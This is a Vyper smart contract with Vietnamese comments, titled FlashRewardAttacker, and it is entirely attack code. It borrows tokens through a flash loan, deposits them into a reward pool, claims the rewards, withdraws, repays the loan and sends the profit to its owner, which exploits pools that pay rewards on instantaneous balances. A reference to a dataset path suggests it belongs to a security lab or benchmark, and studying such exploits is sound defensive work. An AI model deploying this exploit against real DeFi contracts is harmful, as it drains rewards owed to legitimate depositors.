# pragma version 0.4.3
"""
@title FlashRewardAttacker: contract tấn công cặp flashloan/RewardPool
@notice Cần contract vì FlashLender gọi ngược lại hàm onFlashLoan của người vay;
        một tài khoản thường (EOA) không có code nên không nhận được lời gọi này.
@dev    Interface IFlashBorrower nằm trong dataset/common/FlashLender.vy: chữ ký onFlashLoan phải khớp từng kiểu.
"""
from ethereum.ercs import IERC20

interface IRewardPool:
    def deposit(_amount: uint256): nonpayable
    def withdraw(_amount: uint256): nonpayable
    def claim() -> uint256: nonpayable

interface IFlashLender:
    def flashLoan(_receiver: address, _amount: uint256, _data: Bytes[1024]) -> bool: nonpayable

token: IERC20
pool: IRewardPool
lender: IFlashLender
owner: address


@deploy
def __init__(_token: IERC20, _pool: IRewardPool, _lender: IFlashLender):
    self.token = _token
    self.pool = _pool
    self.lender = _lender
    self.owner = msg.sender


@external
def attack(_amount: uint256):
    """Vay chớp nhoáng _amount, xong thì chuyển toàn bộ lợi nhuận cho owner."""
    extcall self.lender.flashLoan(self, _amount, b"")
    assert extcall self.token.transfer(self.owner, staticcall self.token.balanceOf(self))


@external
def onFlashLoan(_initiator: address, _amount: uint256, _fee: uint256, _data: Bytes[1024]) -> bool:
    """approve pool → deposit → claim → withdraw → trả lender (_amount + _fee)."""
    assert msg.sender == self.lender.address, "only lender"
    assert _initiator == self, "only self"
    assert extcall self.token.approve(self.pool.address, _amount)
    extcall self.pool.deposit(_amount)
    extcall self.pool.claim()
    extcall self.pool.withdraw(_amount)
    assert extcall self.token.transfer(self.lender.address, _amount + _fee)
    return True
